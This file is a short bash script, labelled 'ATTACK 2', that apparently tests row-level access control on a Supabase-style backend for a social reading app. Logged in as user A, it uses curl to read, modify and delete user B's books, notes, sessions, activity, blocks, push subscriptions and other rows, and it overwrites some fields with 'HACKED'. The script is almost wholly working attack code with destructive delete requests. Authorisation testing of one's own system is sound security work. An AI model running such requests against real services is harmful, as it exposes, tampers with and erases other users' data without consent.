#!/usr/bin/env bash
# ATTACK 2: Logged in as A, SELECT/UPDATE/DELETE B's rows across tables.
source "$(dirname "$0")/common.sh"
BOOK=853c0f5b-c1c0-402c-a9ff-fe2f18a46f56; NO=11764ef2-f030-4b69-9547-b8aacb63f997; NL=42e9cb33-100a-43f0-b3f7-01ada5e07b42
sel(){ echo ">> SELECT $1"; curl -s "$URL/rest/v1/$1" -H "apikey: $ANON" -H "Authorization: Bearer $TOKA" -w '\n[HTTP %{http_code}]\n'; }
upd(){ echo ">> UPDATE $1 body=$2"; curl -s -X PATCH "$URL/rest/v1/$1" -H "apikey: $ANON" -H "Authorization: Bearer $TOKA" -H "Content-Type: application/json" -H "Prefer: return=representation" -d "$2" -w '\n[HTTP %{http_code}]\n'; }
del(){ echo ">> DELETE $1"; curl -s -X DELETE "$URL/rest/v1/$1" -H "apikey: $ANON" -H "Authorization: Bearer $TOKA" -H "Prefer: return=representation" -w '\n[HTTP %{http_code}]\n'; }

echo "########## user_books (B) ##########"
sel "user_books?user_id=eq.$UIDB&select=*"
upd "user_books?user_id=eq.$UIDB&book_id=eq.$BOOK" '{"current_page":3}'
del "user_books?user_id=eq.$UIDB&book_id=eq.$BOOK"
echo "########## notes (B, all) ##########"
sel "notes?user_id=eq.$UIDB&select=id,page,quote,text"
upd "notes?id=eq.$NO" '{"quote":"HACKED-BY-A"}'
del "notes?id=eq.$NL"
echo "########## likes (B) ##########"
sel "likes?user_id=eq.$UIDB&select=*"
del "likes?user_id=eq.$UIDB&note_id=eq.$NO"
echo "########## replies (B) ##########"
sel "replies?user_id=eq.$UIDB&select=*"
del "replies?user_id=eq.$UIDB"
echo "########## friendships (A-B row, update status) ##########"
upd "friendships?user_id=eq.$UIDA&friend_id=eq.$UIDB" '{"status":"pending"}'
echo "########## sessions (B) ##########"
sel "sessions?user_id=eq.$UIDB&select=*"
del "sessions?user_id=eq.$UIDB"
echo "########## activity (B) ##########"
sel "activity?user_id=eq.$UIDB&select=*"
upd "activity?user_id=eq.$UIDB" '{"read_at":"2020-01-01T00:00:00Z"}'
del "activity?user_id=eq.$UIDB"
echo "########## reports (B) ##########"
sel "reports?reporter_id=eq.$UIDB&select=*"
echo "########## blocks (B) ##########"
sel "blocks?blocker_id=eq.$UIDB&select=*"
del "blocks?blocker_id=eq.$UIDB"
echo "########## ebook_files (B) ##########"
sel "ebook_files?user_id=eq.$UIDB&select=*"
echo "########## push_subscriptions (B) ##########"
sel "push_subscriptions?user_id=eq.$UIDB&select=*"
del "push_subscriptions?user_id=eq.$UIDB"
echo "########## reading_places (B) ##########"
sel "reading_places?user_id=eq.$UIDB&select=*"
upd "reading_places?user_id=eq.$UIDB&book_id=eq.$BOOK" '{"cfi":"HACKED"}'
del "reading_places?user_id=eq.$UIDB"
echo "########## dog_ears (B) ##########"
sel "dog_ears?user_id=eq.$UIDB&select=*"
del "dog_ears?user_id=eq.$UIDB"
